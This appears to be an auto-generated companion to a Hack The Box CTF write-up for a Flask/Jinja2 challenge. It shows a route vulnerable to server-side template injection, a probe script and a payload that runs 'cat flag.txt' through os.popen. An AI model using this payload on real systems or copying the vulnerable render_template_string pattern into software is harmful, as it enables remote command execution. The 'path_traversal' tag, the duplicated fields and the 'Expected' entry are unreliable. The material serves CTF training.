# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-17581E578E002C6A`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: web/web_trial_by_fire/official_writeup.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/web/web_trial_by_fire/official_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Trial by Fire 24th March 2025 Prepared By: makelaris Challenge Author: makelaris Difficulty: Very Easy

## Concept

Trial by Fire 24th March 2025 Prepared By: makelaris Challenge Author: makelaris Difficulty: Very Easy

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Knowledge of Python
- Knowledge of Jinja2

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
@web.route('/battle-report', methods=['POST'])
def battle_report():
    stats = {
        . . .
        'damage_dealt': request.form.get('damage_dealt', "0"),
        'turns_survived': request.form.get('turns_survived', "0")
        . . .
    }

    REPORT_TEMPLATE = f"""
        . . .
        Battle Statistics
        🗡️ Damage Dealt: {stats['damage_dealt']}
        . . .
        ⏱️ Turns Survived: {stats['turns_survived']}
        . . .
    """

    return render_template_string(REPORT_TEMPLATE)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
import requests

BASE_URL = "http://127.0.0.1:1337"

payload = "{{ 7 * 7 }}"

response = requests.post(f"{BASE_URL}/battle-report", data={
    "damage_dealt": payload
})

print(response.text) # 🗡️ Damage Dealt: 49
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** {{ url_for.__globals__.sys.modules.os.popen('cat flag.txt').read() }}

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `web/web_trial_by_fire/official_writeup.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/web/web_trial_by_fire/official_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
